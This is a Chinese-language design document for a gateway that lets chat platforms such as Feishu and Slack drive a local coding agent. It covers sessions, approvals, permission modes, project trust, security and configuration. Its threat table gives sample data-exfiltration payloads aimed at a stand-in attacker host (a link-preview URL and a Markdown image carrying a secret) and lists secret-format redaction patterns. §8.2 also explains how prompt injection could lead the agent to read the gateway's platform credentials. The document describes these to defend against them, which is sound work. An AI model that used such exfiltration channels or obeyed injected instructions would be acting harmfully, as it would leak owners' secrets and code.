1. **绑定**：键是 `(平台实例, 租户, 聊天 id, 话题 id)`，值是 `{会话 id, 项目名, 所有者, 创建时间, 最后使用时间}`，存在 `<home>/chat/state.sqlite`。网关只存映射和它发出的消息 id（用来编辑卡片），**不存对话内容**；对话的唯一真源仍是 agent 的 JSONL v3。
2. **各平台里什么算一个会话**：

   | 平台 | 私聊 | 频道 / 群 |
   |------|------|-----------|
   | Slack | DM 里的当前会话 | 频道里的一个 thread |
   | Teams | 个人聊天里的当前会话 | 频道帖子的回复链；群聊没有线程：一个群聊同一时间一个会话 |
   | 飞书 / Lark | 单聊里的当前会话 | 话题群的话题，或消息的回复话题 |
   | 企业微信 | 单聊里的当前会话 | 群聊没有话题：一个群聊同一时间一个会话 |
   | 钉钉 | 单聊里的当前会话 | 同上 |
   | Google Chat | DM 里的当前会话 | space 里的一个 thread |

   "当前会话"可以用 `/new` 与 `/resume` 切换。
3. **群聊**：只在 `chat.toml` 绑定过的群或频道里工作，并且要 @ 机器人。
4. **项目**：会话开始时确定，之后不变。项目只能按名字选，聊天里**不能**传路径。名字来自 `chat.toml` 的列表；设了 `projects_root`（`[gateway]` 里，一个已有的绝对路径文件夹，默认不设）以后，也可以来自聊天里建的项目。后者是 2026-12-08 加的，下面这组规则是实现时的选择：用户只说了要"创建删除项目"，没有逐条确认这些规则，尤其是"删除"只取消登记、不删文件夹。
   - `/project new <名字>`：在 `projects_root` 下建同名文件夹（那里已有同名的普通文件夹就直接用它），登记为项目并切过去。名字只许字母、数字、`_`、`-`，以字母或数字开头，最长 40 个字符；`new`、`remove` 这类动词和 Windows 的设备名不许。文件夹必须是根目录的直接子文件夹，跟随链接之后再查：文件和符号链接直接拒绝，通向根目录以外的别的链接（例如 Windows 的目录联接）也拒绝。网关每次用到这个项目都再查一遍：文件夹没了，或被链接换掉，它就不是项目。
   - `/project remove <名字>`：只取消登记，**不删**文件夹和里面的文件。`chat.toml` 里的项目、正有任务在跑的项目都不能取消。取消时清掉它的运行器、绑定与 agent 进程。
   - 只在私聊里做，私聊里只有所有者被听到；网关在建和取消之前再查一次所有者。群里的 `/project` 只回这个群绑定的项目。
   - 登记存在 `state.sqlite` 的 `projects` 表（名字不分大小写）。审计日志写 `project_created` 与 `project_removed`。
   - 聊天不做信任决定：已有的文件夹里如果有扩展、skills 或提示文件，照旧等本机信任（§6.3）。
5. **恢复**：网关重启后不主动做任何事；某个绑定收到下一条消息时，再对它的会话调用 `session/resume`。
6. **单一写者**（审计 RM-12；2026-11-29 实现，登记项 X11）：约定放在 agent 里，所有客户端都受益。一个进程写会话文件时持有操作系统的锁（`<home>/sessions/.locks/<文件名>.lock`，进程退出或被杀时自动释放）：一轮从开始到结束持有，轮外的单次写入（切模型、思考等级）短暂持有；写之前先把别的进程追加的内容读进来，接着最新的叶子写，所以不会分叉。读会话（`session/load`、`resume`、`list`）不用锁。另一个进程正在写时，`session/prompt`、`session/set_config_option` 与 `pi/session/delete` 得到错误 `session_in_use`，带持有者的客户端名与 pid；网关把它换成自己的话写进回合卡片。一轮开始时，agent 把别处新写的消息作为历史回放（`isReplay` 加 `pi/synced`），网关不把它们画进回合卡片，只在下一张回合卡片的开头写一行，说明带入了几轮（实测发现单独发一条通知会落在回答下面，因为回放到达时卡片已经发出）。锁是建议性的：1.2.0 及更早的 agent（VS Code 插件 1.14.0 自带的就是）不拿锁，和它同时写仍可能分叉；新的 agent 不会往一个在它读完之后又变长的文件里写。`/resume` 的列表照旧标出最近 10 分钟内被改过的会话。

---

## 5. 消息管线

### 5.1 入站：聊天 → agent

1. **核对来源**：平台实例与租户和配置一致；私聊的对方是所有者，或群在 `chat.toml` 里且发送者在该群的 `users` 白名单里；群消息要 @ 机器人。不满足的一律不处理（默认不回复，免得泄露信息；可以配置一句固定的拒绝语）。
2. **去重**：按平台的事件 id 或消息 id 去重，平台会重投。先在平台要求的时限内确认收到，再异步处理。
3. **整理内容**：去掉 @ 机器人的部分；图片下载后转成 ACP 的图片内容块（agent 支持图片：`prompt_capabilities.image = true`），限制大小与类型；其他文件 v1 不收，回复说明原因。
4. **命令**（§5.3）在网关处理；不认识的 `/xxx` 原样作为提示词交给 agent（agent 用 `available_commands_update` 公布的 `/skill:<name>` 等命令由 agent 自己处理）。
5. **路由**：
   - 会话空闲：`session/prompt`。
   - 会话忙，agent 在 `initialize` 里宣布了 `pi/capabilities.steer`：`pi/session/steer`。结果是 `queued: false, reason: "idle"` 时改发 `session/prompt`；`aborting`、`waiting_for_trust`、`waiting_for_barriers` 时回复"稍后再发"。
   - 会话忙，agent 没有宣布 steer：在网关里排队，回合结束后发。

### 5.2 出站：agent → 聊天

**回合视图**（与平台无关）：状态、累积的回答文字、累积的思考（默认不显示）、工具调用列表（每个：标题、类型、状态、耗时）、计划、用量。网关把 `session/update` 的各类更新（`agent_message_chunk`、`agent_thought_chunk`、`tool_call`、`tool_call_update`、`plan`、`user_message_chunk`、用量更新等）合进这个视图。

**渲染策略**，按平台能力从上往下选：

1. 平台在这种聊天里有原生流式（`caps.stream = "native"` 且 `streamScopes` 包含它）：用它。碰到平台的时长或大小上限时，结束当前流，在同一话题接着开新的。
2. 平台能编辑消息：节流编辑，默认每条消息最多每秒一次（Teams 的指南建议攒 1.5–2 秒再发一次），合并期间的所有增量；收到限流时按平台的退避要求（例如 `Retry-After`）等待。
3. 都不行：只发最终结果，期间用"输入中"状态或一条状态消息。

**最终消息**：回合结束时发一条普通消息（会留在聊天记录里），Markdown 转成平台的格式；平台不支持的结构（表格等）降级为代码块；超过单条上限时按段落与代码块的边界拆开，或作为 `.md` 文件发送。末尾一行摘要：停止原因、改动的文件与行数、token、上下文占比。

**工具调用**：默认每个调用一行（"🔧 `bash` `npm test` — ✅ 退出码 0，3.2 s"），**不发输出**。群和频道里，审批发到所有者私聊时（`approvals_in_dm = true`，默认），回合卡片的这一行只写工具名（`bash`、`edit`），不写命令、路径或代码，理由与 §6.1 第 5 条相同（2026-12-10 改，PR 158 评审第 14 条；实现者的选择，用户没有确认；`approvals_in_dm = false` 时审批卡片本来就在群里显示命令，这一行照旧完整）。`tool_output = "on_request"` 时，行尾有"查看输出"按钮，只有所有者能点，输出作为文件发到私聊。

**改动与 diff**：`write`、`edit` 显示"📝 `src/x.py` +12 −3"。网关与 agent 在同一台机器上，可以像 VS Code 插件那样在审批前读原文件，生成 diff；"查看 diff"按钮把补丁作为文件发出。

**思考**：默认不发。`/thinking show` 打开后，作为可折叠的部分（平台支持时）或单独一条消息。

**Auto 的提示**：agent 自己发的 Auto 进入与询问提示，原样显示。

### 5.3 命令

平台支持原生斜杠命令或菜单的（Slack、Teams 的命令菜单、飞书的机器人菜单等），注册成原生命令；同时都接受以 `/` 开头的文字。2026-12-08 起 Slack 的原生斜杠命令已经实现（§3.3 Slack 第 5 条：`/zycode-<名字>`，只在私聊里）；其余平台的菜单还没做。没有命令菜单的平台（企业微信）靠 `/help` 的按钮卡片。命令表只有一份（`commands.py`）：Slack 的 manifest、`/help` 的文字与按钮、`/` 开头文字的解析都从它来。

| 命令 | 作用 | 谁能用 |
|------|------|--------|
| `/pair <码>` | 配对所有者 | 只在私聊里、只在还没有所有者时回答（2026-12-10 改，PR 158 评审第 18 条；有所有者以后只回答所有者）。码一次有效，10 分钟过期；一个码错 5 次即作废，所有者在本机重新生成（原来是"错 5 次锁 1 小时"，陌生人能借此把所有者锁在外面） |
| `/new` | 当前聊天开新会话 | 所有者、白名单用户 |
| `/projects` | 列出项目：当前的、聊天里建的各有标记 | 所有者（私聊） |
| `/project <名字>` | 选项目（`chat.toml` 里的，或聊天里建的） | 所有者（私聊；群里只回绑定的项目） |
| `/project new <名字>`、`/project remove <名字>` | 在 `projects_root` 下建项目，或取消登记（不删文件夹），见 §4 第 4 条 | 所有者（私聊） |
| `/sessions`、`/resume`、`/resume <序号>` | 列出本项目的会话（每个带"恢复"按钮），或恢复列表里的第几个 | 所有者 |
| `/stop` | `session/cancel` | 所有者、发起该回合的白名单用户 |
| `/btw <问题>`、`/btw end` | X10 旁路问答 | 所有者、白名单用户 |
| `/mode ask`、`/mode auto` 或 `/mode always-approve` | 按会话切换模式；`auto` 要 `allow_auto`；`always-approve` 要 `allow_always_approve`，私聊和群里都能用，要会话空闲；群里还有别的成员时，聊天在模式开着时只听所有者的（§6.2） | 所有者 |
| `/model`、`/thinking` | 列出并切换 agent 公布的配置项（`model`、`thought_level`），用 `session/set_config_option` | 所有者 |
| `/status` | 项目、会话、模型、模式、上下文占比、等待中的审批 | 所有者、白名单用户 |
| `/help` | 命令列表（加上 agent 公布的命令），和每个不需要参数的命令的按钮；点按钮等于发那条命令，授权照旧 | 任何允许的人 |

---

## 6. 审批、权限模式与项目信任

### 6.1 工具审批

1. agent 的 `session/request_permission` → 审批卡片。卡片内容：
   - 标题与工具类型；Auto 问的时候，标题里有 Auto 的原因。
   - **完整的**命令、路径、代码或脚本：`bash` 的 `command`；`write` 与 `edit` 的路径和 diff 摘要；`codemode` 的 `code`；`workflow` 的 `script`，或内置 workflow 的名字与 `args`；MCP 工具的名字与参数。VS Code 插件的规则是"长文本可以滚动，但从不截断"；聊天里放不下时，正文放前若干行并写明"完整内容见附件"，同时把全文作为文件发出。**不许悄悄截断。**
   - **实现状态**（2026-12-08）：所有者在真实的企业微信里报告：审批文件修改时显示了全文（`write` 的 `content`，`edit` 的 `edits` 以 JSON 显示）。已定，第一步只改 `edit`：用请求里的 `oldText` 和 `newText` 生成 diff，不读文件（用户，2026-12-08）。实现在 `render/diff.py`：改动的每一行都显示，上下各留 3 行不变的行，省掉的行写明条数，并给出 `+N -M`。`write` 暂时照旧显示整个新文本；按设计文档读旧文件做 `write` 的 diff 没有做，因为被改掉的旧行会发到聊天平台；也没有定要不要做。"全文作为文件发出"也没做。`edit` 的新显示只有单元测试，没有在任何平台上看过。
2. 按钮来自请求里的选项（工具调用是 `allow-once` 与 `reject-once`）。按钮的值里带 `(绑定 id, 审批 id, nonce)`。
3. 点按钮时网关检查四件事：事件来自配置的租户；点的人是所有者或该绑定的 `approvers`；审批仍在等待；nonce 对得上。第一个有效的点击生效，卡片改成"已允许 / 已拒绝 · 谁 · 时间"，按钮去掉。别人点了，平台支持时回一条仅对方可见的"你不能审批这个请求"，并记进审计日志。
4. **超时**：`approval_timeout_minutes`（默认 30）到了还没人答，网关选 `reject-once`，卡片改成"超时，已拒绝"。
5. **频道和群里的审批默认发到所有者的私聊**（`approvals_in_dm = true`）。命令里可能有密钥或内部地址，群里只显示"等待所有者审批"。在 Teams 里这要用配对时记下的会话引用（§3.3）；在企业微信里主动发消息的能力待核实，核实前审批只能挂在当前回复里（§3.3）。
6. `/stop` 或 agent 取消请求时，等待中的审批按"取消"结束，卡片同步更新。

### 6.2 权限模式

1. 新会话的起始模式来自 `chat.toml` 的 `start_mode`：`ask`（默认）、`auto`（要 `allow_auto = true`）或 `always-approve`（要 `allow_always_approve = true`，见第 3 条）。
2. `auto` 要 `allow_auto = true`。Invariant 9c 说 Auto 不是沙箱：读文件、`grep` 等不问就运行，内容会进模型；在聊天场景里，它们还可能出现在发回聊天的回答里。所以默认不开。
3. **`always-approve` 是所有者的选择，默认关闭。** 已定，把原来的"永远不能从网关进入"改成下面这样（用户，2026-12-09）。理由是用户在真实使用里报告：一轮对话要点几十次"允许"，模型又偏爱 `bash`，每条命令都不同，逐条审批没法用。规则：
   1. 没有 `allow_always_approve = true`，聊天里的任何会话都进不去：`start_mode = "always-approve"` 使配置校验失败，`/mode always-approve` 被拒绝。
   2. **私聊，以及只有所有者发言的群，都能用；群里还有别人时，另有三条规则。** 已定，群里所有者 @ 机器人也能用 `always-approve`（用户，2026-12-09）。下面的三条规则是实现者的取舍，用户还没有确认。群里除了所有者，`users` 里的别人也能给 agent 派任务；原来，所有者对每个调用的审批，是他们与开发机之间唯一的一道门，模式一开这道门就没了，他们写的每一句话都会不经询问地运行。所以，在 `users` 里除了所有者还有别人的群里：
      1. 会话总从 `ask` 开始，`start_mode` 对它不起作用；只有所有者发的 `/mode always-approve` 能进（别人发的，照旧被拒绝，没有回答）。只有所有者发言的群（`users` 为空，或只有所有者），规则和私聊一样，`start_mode` 也起作用。
      2. 进入时，聊天换成一个**新**会话：旧会话里可能有别人写的内容，在这个模式下会被不经询问地执行。旧会话还在；`/mode ask` 之后，用 `/sessions` 与 `/resume` 找回。例外：这个模式自己开的会话，而且之后只有所有者在里面写过（运行器在内存里记着它，别人的消息一进来就清掉）：agent 因空闲停掉后它原样接回，所有者先 `/mode ask` 再 `/mode always-approve` 时也原样接回。网关重启后这个记忆没有了，会换新会话。
      3. 模式开着的时候（包括所有者已经要了这个模式、但会话还没打开的时候），聊天**只处理所有者的消息**。别人的消息不交给 agent，网关回一条说明，审计日志记一行 `refused`（`reason` 是 `owner_only`）。`/status`、`/help`、`/stop`、`/btw` 照旧可用：它们不运行工具（`/btw` 没有工具）。`/resume` 在模式开着时被拒绝，因为它会接回一个可能有别人内容的会话。所有者发 `/mode ask` 后，别人又能使用。
      有话题的平台（飞书、Slack）里，模式属于那个话题的会话；别人另开的话题是新会话，从 `ask` 开始。企业微信一个群只有一个会话，所以是整个群。
      这三条的另一种做法（G）是：模式只对所有者的回合生效，别人的回合照旧审批。它让别人不必停下来，但要在网关里按回合改写审批，排队与 steer 的边界多，会话历史里混着两种来源的内容；没有采用，用户要的话可以再做。
   3. **按会话生效，用 X7。** 网关用 `_meta.yoloMode: true` 打开会话（`session/new`、`session/resume`）。标准的 `session/set_mode` 只收 `ask` 和 `auto`（agent 的决策 D6），所以它只是出去的路：`/mode ask`。网关仍然**从不发 X8**（`pi/yolo_mode_changed`）：它没有会话 id，会移动同一进程里每一个会话，群里的也一样（审计 RM-10）。
   4. `/mode always-approve` 要会话空闲（队列里也没有等待的消息：排队的消息可能来自别人，不能在这个模式里才开始）：重新打开会话会换掉 agent 里的 harness，不能在回合中间做。有消息的会话用 `session/resume` 带标志重新打开，历史不丢；一条消息都没有的会话没有文件（agent 把模型与思考级别的选择压在内存里，到第一条消息才写），agent 把这样的 `resume` 当成"已经打开，什么都不做"，会丢掉标志，所以网关改为开一个带标志的新会话，并把所有者在旧会话里用 `/model`、`/thinking` 选的模型与级别设到新会话上。已知的限制：网关只在自己开的会话上知道它是空的；网关重启后接回的没有消息的会话，被当成有消息的，`/mode always-approve` 会因 agent 丢了标志而失败（所有者会被告知，其他不变）；先发 `/new` 再发 `/mode always-approve`，或用 `start_mode`。有测试固定这个行为（`test_a_blank_session_that_a_restart_brought_back_is_not_taken_for_blank`）。
   5. agent 没有进入这个模式（旧 agent，丢了标志）时，会话停在它有的那个更严的模式；网关告诉所有者，并把聊天改回 `ask`。`agent.toml` 里的 `permission = "always-approve"`，在聊天不想要这个模式时，照旧被切回 `ask`。
   6. 项目信任问题不是工具调用，不受这个模式影响：网关仍然答"否"（§6.3）。
   7. 审计日志里，每个在这个模式下运行的会话都有一行 `always_approve`（平台、聊天、项目、会话、怎么进入的：`command`、`new` 或 `resumed`，是不是群，群里有没有别人）。
   8. 对用户的说明要写明：这个模式下，agent 在开发机上以所有者的权限运行模型写的每一条命令（包括 `bash`），没有任何询问；它不是沙箱，提示注入也走得通这条路。进入时网关发一条这样的说明（群里还有别人时，再说明别人暂时不被处理、换了新会话），新会话开始时再提醒一次。
   9. 挡住别人的检查做两次：网关在下载图片之前看一次，会话在拿到自己的锁之后再看一次。模式是在同一把锁下设置的，所以消息在路上时模式被设置，也挡得住（有测试）。

### 6.3 项目信任

agent 的信任问题也走 `session/request_permission`（`pi_agent_cli/trust_prompt.py`）。它的形状是一个现有但没有登记的约定，VS Code 插件靠它识别（`vscode/src/core/chat-controller.ts` 的 `looksLikeTrustRequest` 与 `hasTrustOptions`）：

- 工具调用 id 以 `trust-` 开头；
- `rawInput` 有 `project` 与 `resources` 两个字段；
- 恰好两个选项：`dont-trust-project`（`reject_once`）与 `trust-project`（`allow_always`）。

网关的规则：

1. 符合这个形状的请求：**不显示按钮**，立刻选 `dont-trust-project`，并在话题里说明哪些资源没有加载、怎样在本机信任（§1.6）。
2. 像信任问题但形状对不上（例如 id 以 `trust-` 开头，选项却不同）：同样拒绝，并记进审计日志（失败时关闭）。
3. 理由：信任一个项目，会在开发机上运行该项目的 Python 扩展（Invariant 9）。设计上它特意躲开"顺手批准"的通道（审计 P7-02）。手机上的一个按钮正是那种通道（审计 RM-11）。
4. 识别函数从 `chat-controller.ts` 抽到 `clients/core/trust.ts`，VS Code 插件与网关共用一份。建议把这个形状登记进 ACP 扩展登记（作为在用的项，只补文档），以后再考虑在请求的 `_meta` 里加一个明确的类型键（新项，要过五条准入规则）（CG-D9）。

### 6.4 网关永远不做的事

1. 不让所有者以外的人把会话切进 `always-approve`；没有 `allow_always_approve` 时，不让任何会话进入；群里还有别人时，模式开着就不把别人的消息交给 agent；不发 X8（§6.2 第 3 条）。
2. 不对信任问题答"是"。
3. 不用 `-p`（headless）启动 agent。
4. 不把自己的凭据传给 agent 进程。
5. 不处理白名单以外的人、配置以外的租户发来的消息。
6. 不让聊天指定文件系统路径。（`/project new` 给的是名字，不是路径：网关按固定的规则在 `projects_root` 下建文件夹，见 §4 第 4 条。聊天不能删文件夹或文件。）
7. 不在未经所有者请求时发工具输出。
8. 不开链接预览，不渲染远程图片。
9. 不关 webhook 入口的令牌校验，不把入口绑到 `127.0.0.1` 以外的地址。

---

## 7. 安全与隐私

### 7.1 威胁与对策

| 威胁 | 对策 |
|------|------|
| 群里的其他人给 agent 下指令（提示词注入、越权） | 只处理所有者与白名单用户的消息；别人的消息不进 agent；引用转发的内容算所有者自己的输入 |
| 别的租户的人（Slack Connect 共享频道、Teams 外部访问、跨企业群）发消息或点按钮 | 每个事件都核对租户 id；对不上就丢弃 |
| 别人点审批按钮 | 每次点击核对身份；审批默认发到私聊 |
| 旧按钮、重放、平台重投 | 按钮带 nonce 与审批 id；只认等待中的审批；事件按 id 去重 |
| 手机上一键信任恶意仓库 | 信任问题永远自动拒绝（§6.3） |
| 伪造的 Teams 请求打到公网入口 | 入口只绑 `127.0.0.1`，公网一侧经隧道或反向代理；每个请求校验 Bot Connector 的 JWT 与租户；限制请求体与速率；没有关校验的开关（§2.5） |
| 平台凭据泄露给模型 | 凭据不放 `local.env`（agent 启动时把它读进自己的环境：`packages/pi-agent-cli/pi_agent_cli/__main__.py` 第 294 行）；网关启动 agent 时去掉自己的凭据变量；测试覆盖（§10） |
| 模型借链接预览外传数据：回答里放 `https://攻击者/?q=<密钥>`，平台的服务器展开预览时就把数据送出去了，不用人点 | 每条消息都关闭链接与媒体预览（Slack 的 `unfurl_links` 与 `unfurl_media` 设为 false）；Teams、飞书/Lark、企业微信、钉钉能否关闭待核实，不能关时把回答里的链接改成不可点的代码样式 |
| 模型借 Markdown 图片外传数据（`![](https://攻击者/?q=…)`） | 回答里的图片语法一律改成纯文本链接，不渲染 |
| 密钥出现在回答或输出里 | 尽量少发（默认不发工具输出）；发出前做脱敏：已知值精确替换（网关自己的凭据、`local.env` 里的值、`agent.toml` 的 `api_key_env` 指向的变量），再按常见格式匹配（`sk-…`、`AKIA…`、`ghp_…`、`xox?-…`、私钥头等）。这是尽力而为，不是保证 |
| 网关被滥用烧掉模型额度 | 同时进行的回合数上限、每人每小时回合数上限（配置） |
| 手机丢失、聊天账号被盗 | `zycode-chat unpair` 或在本机停掉网关立即生效；可以配置"所有者以外没有任何人"；审计日志可查。企业里，管理员也可以直接停用机器人 |

### 7.2 实现要求（会写成测试）

1. 所有出站消息经过同一个 `render` 出口，出口统一做：脱敏、链接与图片处理、关预览参数、长度拆分。适配器不能绕过它。
2. 每个动作在执行前查一次授权表（§5.3 与 §6.1），授权失败写审计日志。
3. 配置校验失败（没有 `allow_always_approve` 的 `always-approve`、相对路径、项目路径不存在、平台未知、webhook 平台缺少租户或 App ID）时，网关拒绝启动并说明原因。
4. 启动 agent 时用显式的环境：从网关的环境出发，去掉凭据变量（按名字前缀与精确名字两种规则），再加上 agent 需要的（`PI_HOME` 等）。审计 RM-18 指出：作为服务运行时，`PATH` 可能只有系统目录，`bash` 工具会找不到用户装的程序。`chat.toml` 的 `env = "login-shell"` 让网关启动时运行一次用户的登录 shell 取环境（VS Code 也这样做），`env = "inherit"` 直接继承。
5. 凭据文件权限 `0600`，归当前用户；权限不对时拒绝读取（Windows 上检查 ACL，或用系统的凭据管理器）。

### 7.3 隐私说明（写进用户文档）

1. 发到聊天里的一切（回答、工具名、命令、diff、文件）都会存到平台的服务器上，保存多久由平台与所在组织的设置决定（保留策略、电子取证、DLP）。网关删不掉已发出的内容。
2. 聊天网关不是沙箱。它只多加了一道审批与身份的门；Auto 的限制照旧适用（Invariant 9c）。
3. 模型的请求照旧从开发机直接发到模型服务商，网关不经手。
4. 用 Teams 的中继（CG-D10）或组织的反向代理时，它们也能看到明文。

### 7.4 企业部署

1. **管理员的参与**：在多数组织里，机器人要管理员批准或发布：Slack 的应用安装审批、Teams 的自定义应用上传策略或组织应用目录、飞书/Lark 企业自建应用的发布、企业微信与钉钉的企业应用。`zycode-chat setup` 为每个平台输出一页"给管理员的说明"：要开的权限、事件、回调，以及网关会发什么、不会发什么。
2. **凭据归属**：机器人的凭据属于组织。管理员随时可以停用机器人，网关立即失效；这也是"手机丢了"的兜底。
3. **组织的输出策略**：有的组织不允许把代码或 diff 发进聊天。`chat.toml` 的平台级设置可以把 `tool_output`、`diff`、回答的最大长度收紧。注意这只是开发者本机的配置，不是组织能强制的策略；组织能强制的是机器人本身（权限、可用范围、停用）。
4. **数据驻留**：飞书与 Lark 是两套平台（域名不同）；Teams 的数据在组织所在的地域。按组织的要求选平台实例。
5. **网络**：公司代理下，SDK 要走 `HTTPS_PROXY`（WebSocket 也要能过代理）；企业防火墙可能只允许特定域名，setup 的说明里列出每个平台要访问的域名。

---

## 8. 配置、凭据与命令行

### 8.1 `<home>/chat.toml`

`<home>` 是 `pi_home()`（`PI_HOME`，否则 `~/.pi-python`；路线图的 `~/.zycode` 定下来以后跟着走）。只有网关读这个文件，agent 不读。

```toml
[gateway]
# agent_command = ["zycode-agent"] # 不写：先找本程序旁边与 PATH 上的 zycode-agent，再用 python -m pi_agent_cli
start_mode = "ask"               # ask | auto（要 allow_auto = true） | always-approve（要 allow_always_approve = true；对还有别人发言的群不起作用）
allow_auto = false
allow_always_approve = false     # true：可以用 /mode always-approve（或 start_mode），之后没有任何调用会问你（§6.2 第 3 条）
approval_timeout_minutes = 30
approvals_in_dm = true
idle_agent_minutes = 20
max_active_turns = 3
show_thinking = false
tool_output = "none"             # 第一版只有 none；on_request 在 G2
env = "login-shell"              # login-shell | inherit
language = "zh"                  # 网关自己的文字：zh | en
update_interval_seconds = 1.0    # 卡片最多多久更新一次
# projects_root = "/home/me/work/chat-projects"  # 不写：聊天里不能建项目；写了：必须是已有的绝对路径文件夹（§4 第 4 条）
backend = "agents"               # agents | daemon（§13；已定，默认 agents（用户，2026-12-10））
# daemon_command = ["zycode-daemon"]  # 不写：ZYCODE_DAEMON_BIN，再找本程序旁边与 PATH 上的 zycode-daemon
# daemon_engine = "python"       # python | rust；不写：daemon 的默认引擎

[[projects]]
name = "zycode"
path = "/home/me/work/zycode"    # 必须是绝对路径

[[platforms]]
id = "feishu"
type = "feishu"                  # 第一版只有 feishu
domain = "feishu"                # feishu（open.feishu.cn）| lark（open.larksuite.com）
# tenant = "<tenant_key>"        # 不写：配对时记下所有者的租户，之后只认它
# owner = "ou_..."               # 不写：所有者由 zycode-chat pair 配对，存在 chat/state.sqlite

[[channels]]                     # 可选：把群绑定到一个项目
platform = "feishu"
chat_id = "oc_..."
project = "zycode"
users = []                       # 除所有者外，谁能在这里给 agent 发消息
approvers = []                   # 除所有者外，谁能审批这里的会话
```

所有者不写进 `chat.toml`：配对时存进 `state.sqlite`，免得网关改写用户的配置文件。§2.6 与第二版的 Slack、Teams、企业微信条目，等那些平台实现时再加回来。

### 8.2 凭据

存在 `<home>/chat/credentials.toml`（`0600`），或系统的凭据管理器（macOS 钥匙串、Windows 凭据管理器、Linux Secret Service），按 `[[platforms]]` 的 `id` 分组。**不放进 `local.env`**，因为 agent 启动时会把 `local.env` 读进自己的环境，模型就能用 `bash` 读到。

**这只挡住了环境变量这一条路。** agent 的 `read` 工具声明自己无害，`ask` 和 `auto` 都不问就执行，而这个文件就在 agent 自己的 home 里：一个让模型去读它的提示（来自所有者、群里列出的 `users`，或 agent 读到的网页、文件）会把平台密钥带进模型上下文、会话文件和发给模型服务商的请求。发到聊天里的文字会被脱敏，明文不会出现在聊天里。真正的边界是沙箱（`zypi --sandbox`、容器或虚拟机）。所以默认存进系统凭据管理器（PR 158 评审第 3 条，2026-11-30 决定）：`keyring`，服务名 `zycode-chat`，账户 `<platform id>@<home>`，值是该平台凭据的 JSON。`read`、`grep`、`find` 碰不到凭据管理器里的条目；`bash` 能（`security`、`secret-tool`、一行 Python），而 `ask` 对每个 `bash` 调用都会问。同一用户的进程之间，边界仍然是沙箱。没有凭据管理器的机器（无桌面会话的服务器、容器）退回到文件，`setup`、`status`、`run` 都会提示。`[gateway] credential_store = "auto" | "keyring" | "file"`；`zycode-chat credentials --to-keyring` 把旧文件迁进凭据管理器并删除文件。另一条路线（给 agent 的文件工具加受保护路径）没有采用：它要改不变量 8。

```toml
[slack-main]
bot_token = "xoxb-…"
app_token = "xapp-…"             # Socket Mode

[teams-corp]
client_secret = "…"              # 或用证书、托管标识

[feishu-cn]
app_id = "cli_xxx"
app_secret = "…"

[wecom-corp]
bot_id = "…"
secret = "…"
```

### 8.3 网关自己的数据

| 路径 | 内容 |
|------|------|
| `<home>/chat/state.sqlite` | 绑定、网关发出的消息 id、Teams 的会话引用、聊天里建的项目（名字与文件夹）。没有对话内容。`/sessions` 列表的序号不存这里，只在内存里 |
| `<home>/chat/audit.log` | 配对、审批（谁、什么、何时、结果）、被拒绝的授权与租户、项目的新建与取消登记 |
| `<home>/chat/logs/` | 运行日志（不写消息正文，只写 id 与类型） |

### 8.4 安装与命令行

1. 分发：PyPI 包 `pi-chat-gateway-py`（还没有发布；`release.yml` 里还没有它）。仓库里：`pip install -e "./packages/pi-chat-gateway[feishu]"`。要求 Python 3.11 以上，agent 1.2.0 以上。
2. agent：`agent_command`；否则本程序旁边或 `PATH` 上的 `zycode-agent`；否则本环境的 `python -m pi_agent_cli`（网关依赖 `pi-agent-cli-lc`）。

```text
zycode-chat setup [--platform <type>]   # 选平台、填凭据、测连接、生成给管理员的说明与模板
zycode-chat pair --platform <id>        # 打印配对码
zycode-chat unpair --platform <id>      # 清掉所有者
zycode-chat run                         # 前台运行
zycode-chat status                      # 各平台的连接、绑定、正在跑的回合、等待中的审批
```

v1 只在前台运行，文档给出 systemd 用户单元、launchd 与 Windows 计划任务的示例；以后再加 `install-service`。

---

## 9. 决策

**已定（所有者，2026-11-28）**：首发飞书；用 Python 开发；第一版只做个人功能，不引入团队；其余按下表的推荐。

| # | 决策点 | 定下的 | 说明 |
|---|--------|--------|------|
| CG-D1 | 平台的先后 | **飞书 / Lark 首发** | Slack、Teams、企业微信、钉钉在后面（§11） |
| CG-D2 | 实现语言 | **Python，`packages/pi-chat-gateway/`** | 飞书有官方 Python SDK（`lark-oapi`）；测试直接对着真实 agent 跑。企业微信长连接的官方 SDK 只有 Node.js，做企业微信时再议 |
| CG-D3 | 第一版范围 | **个人模式**，不引入团队 | 一个所有者；绑定的群可以另列 `users` 与 `approvers` |
| CG-D4 至 CG-D9 | 权限模式、项目信任、工具输出、与 Phase 4 的关系、分发、信任问题的协议 | **按推荐**（见下表；CG-D4 已在 2026-12-09 由用户改动） | — |
| CG-D10、CG-D11 | Teams 的入口、企业微信的主动消息 | 第一版不涉及 | 做这两个平台时再定 |

第二版的推荐（CG-D1、CG-D2 已被上面取代）：

| # | 决策点 | 推荐 | 备选 |
|---|--------|------|------|
| CG-D1 | 平台的先后 | **G1：Slack 与飞书/Lark**（都是长连接、SDK 成熟、有卡片按钮与流式，正好是两类不同的卡片格式，能尽早验证适配器接口）；**G2：Teams 与企业微信**（Teams 要公网入口，企业微信有待核实的限制）；之后钉钉、Google Chat | 先做 Teams（如果它是最主要的用户群） |
| CG-D2 | 实现语言与位置 | **TypeScript：`apps/chat-gateway/`，共享模块抽到 `clients/core/` 与 `clients/node/`**。理由：四个必须的平台在 Node 上都有官方 SDK，企业微信长连接的官方 SDK 只有 Node 版；能直接复用 VS Code 插件的 `acp-connection.ts`（已有 X9、X10 的客户端调用）与信任问题的识别；与路线图 Phase 1 的 `clients/core` 方向一致 | Python：`packages/pi-chat-gateway/`。Slack、Teams、飞书/Lark、钉钉、Google 都有官方 Python SDK，也能直接用 pytest 与 `tests/_tool_agent.py` 测；但企业微信要用个人项目的 SDK 或自己实现协议，ACP 客户端一侧要再写一份 |
| CG-D3 | v1 范围 | **个人模式**：一个所有者（可另列审批人），私聊为主，群和频道要绑定 | 一开始就做团队模式（要按用户隔离进程与额度，工作量大很多） |
| CG-D4 | 权限模式 | **默认 `ask`；`auto` 要 `allow_auto`；`always-approve` 默认关闭，所有者用 `allow_always_approve = true` 打开后，私聊与群里都能用；群里还有别人发言时，模式开着，聊天只听所有者的。** 已定，把原来的"`always-approve` 永远不行"改成这样（用户，2026-12-09）：一轮对话要点几十次"允许"，模型偏爱 `bash` 而每条命令都不同，逐条审批没法用。同日又定：群里所有者 @ 机器人也能用（用户，2026-12-09）；这个群里还有别人时的三条规则（新会话、只听所有者、不能 `/resume`）是实现者的取舍，用户未确认。细则见 §6.2 第 3 条 | 允许 `auto` 作为默认；`always-approve` 永远不行（原来的推荐） |
| CG-D5 | 项目信任 | **聊天里永远自动拒绝**，本机信任后生效（建议作为固定规则，不做成选项） | — |
